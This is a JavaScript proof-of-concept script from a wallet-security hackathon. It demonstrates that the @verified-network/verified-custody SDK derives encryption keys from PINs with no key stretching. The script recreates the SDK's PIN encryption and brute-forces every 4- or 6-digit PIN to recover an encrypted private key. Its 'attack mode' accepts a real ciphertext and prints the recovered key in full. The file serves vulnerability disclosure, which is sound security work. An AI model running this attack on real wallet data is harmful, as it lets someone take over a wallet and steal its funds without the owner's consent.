/**
 * ============================================================
 * Verified Wallet Security Hackathon — Proof of Concept
 * Finding: VW-02 Weak PIN-Based Key Derivation
 * ============================================================
 *
 * This PoC demonstrates that @verified-network/verified-custody
 * uses encodeBytes32String() for PIN-based key derivation,
 * providing no key stretching and enabling trivial brute-force.
 *
 * Usage:
 *   npm install
 *   node bruteforce_pin.mjs [--digits 4|6] [--encrypted <blob>]
 *
 * The script replicates the vulnerable code path using the same
 * dependencies (ethers, crypto-js) as the SDK.
 */

import { randomBytes } from 'crypto';
import CryptoJS from 'crypto-js';
import { encodeBytes32String } from 'ethers';

// ============================================================
// VULNERABLE CODE PATH (from @verified-network/verified-custody)
// ============================================================
//
// The SDK imports encodeBytes32String from ethers (line 5645):
//   import { encodeBytes32String as He } from "ethers";
//
// In the PIN encryption path (lines 5687-5690):
//   if (g) m = await nt(A, g, K);  // Passkey path (secure)
//   else {
//       let c = He(K);             // K = PIN
//       m = tt(A, c)               // tt = CryptoJS.AES.encrypt
//   }
//
// This is the vulnerable pattern we replicate below.
// ============================================================

/**
 * Key derivation as used in the SDK.
 * He(K) = encodeBytes32String(pin)
 */
function deriveKeyFromPin_VULNERABLE(pin) {
    return encodeBytes32String(pin);
}

/**
 * Encryption as used in the SDK.
 * tt = (e, t) => ln.AES.encrypt(e, t).toString()
 */
function encryptPrivateKey(privateKey, pin) {
    const key = deriveKeyFromPin_VULNERABLE(pin);
    return CryptoJS.AES.encrypt(privateKey, key).toString();
}

/**
 * Decryption as used in the SDK.
 * rt = (e, t) => { let r = ln.AES.decrypt(e, t); return r.toString(da.enc.Utf8); }
 */
function decryptPrivateKey(encryptedPk, pin) {
    const key = deriveKeyFromPin_VULNERABLE(pin);
    const decrypted = CryptoJS.AES.decrypt(encryptedPk, key);
    return decrypted.toString(CryptoJS.enc.Utf8);
}

// ============================================================
// BRUTE-FORCE ATTACK
// ============================================================

function bruteForcePin(encryptedPk, digits = 4) {
    const max = Math.pow(10, digits);
    const startTime = Date.now();

    for (let i = 0; i < max; i++) {
        const pin = i.toString().padStart(digits, '0');

        try {
            const decrypted = decryptPrivateKey(encryptedPk, pin);
            if (decrypted && /^0x[a-fA-F0-9]{64}$/.test(decrypted)) {
                const elapsed = (Date.now() - startTime) / 1000;
                return { pin, privateKey: decrypted, attempts: i + 1, elapsed };
            }
        } catch (e) {
            // Wrong key, continue
        }
    }
    return null;
}

// ============================================================
// MAIN
// ============================================================

function parseArgs() {
    const args = process.argv.slice(2);
    let digits = 4;
    let encrypted = null;

    for (let i = 0; i < args.length; i++) {
        if (args[i] === '--digits' && args[i + 1]) {
            digits = parseInt(args[i + 1], 10);
        }
        if (args[i] === '--encrypted' && args[i + 1]) {
            encrypted = args[i + 1];
        }
    }
    return { digits, encrypted };
}

async function main() {
    const { digits, encrypted } = parseArgs();

    console.log('='.repeat(70));
    console.log('VW-02: Weak PIN-Based Key Derivation — Proof of Concept');
    console.log('Package: @verified-network/verified-custody');
    console.log('='.repeat(70));
    console.log();

    let encryptedPk, realPin, realPrivateKey;

    if (encrypted) {
        // Attack mode: brute-force provided ciphertext
        console.log('[MODE] Attacking provided ciphertext');
        encryptedPk = encrypted;
        realPin = null;
        realPrivateKey = null;
    } else {
        // Demo mode: generate test data
        console.log('[MODE] Demonstration with generated test data');
        console.log();

        // Generate cryptographically random private key
        realPrivateKey = '0x' + randomBytes(32).toString('hex');
        realPin = Math.floor(Math.random() * Math.pow(10, digits))
            .toString().padStart(digits, '0');

        console.log('[1] WALLET CREATION');
        console.log('    Private Key:', realPrivateKey.slice(0, 18) + '...' + realPrivateKey.slice(-8));
        console.log('    User PIN:', realPin);
        console.log();

        console.log('[2] ENCRYPTION (vulnerable path)');
        const key = deriveKeyFromPin_VULNERABLE(realPin);
        console.log('    encodeBytes32String("' + realPin + '")');
        console.log('    Derived key:', key.slice(0, 22) + '...');

        encryptedPk = encryptPrivateKey(realPrivateKey, realPin);
        console.log('    Ciphertext:', encryptedPk.slice(0, 44) + '...');
        console.log();
    }

    console.log('[3] BRUTE-FORCE ATTACK');
    console.log('    Target: ' + digits + '-digit PIN (' + Math.pow(10, digits).toLocaleString() + ' combinations)');
    console.log('    Running...');
    console.log();

    const result = bruteForcePin(encryptedPk, digits);

    if (result) {
        console.log('    PIN CRACKED');
        console.log('    ─────────────────────────────────');
        console.log('    PIN Found:', result.pin);
        console.log('    Time:', result.elapsed.toFixed(3), 'seconds');
        console.log('    Attempts:', result.attempts.toLocaleString());
        console.log('    Rate:', Math.floor(result.attempts / result.elapsed).toLocaleString(), 'attempts/sec');
        console.log();

        if (realPin !== null) {
            console.log('[4] VERIFICATION');
            console.log('    Expected PIN:', realPin);
            console.log('    Found PIN:   ', result.pin);
            console.log('    Match:', realPin === result.pin ? 'YES' : 'NO');
            console.log();
            console.log('    Expected PK:', realPrivateKey.slice(0, 18) + '...' + realPrivateKey.slice(-8));
            console.log('    Recovered:  ', result.privateKey.slice(0, 18) + '...' + result.privateKey.slice(-8));
            console.log('    Match:', realPrivateKey === result.privateKey ? 'YES' : 'NO');
        } else {
            console.log('[4] RECOVERED KEY');
            console.log('    Private Key:', result.privateKey);
        }
    } else {
        console.log('    PIN not found in ' + digits + '-digit space');
    }

    console.log();
    console.log('='.repeat(70));
    console.log('Finding: PIN-based encryption uses encodeBytes32String (no stretching)');
    console.log('Impact: Private key recoverable via offline brute-force');
    console.log('='.repeat(70));
}

main().catch(console.error);
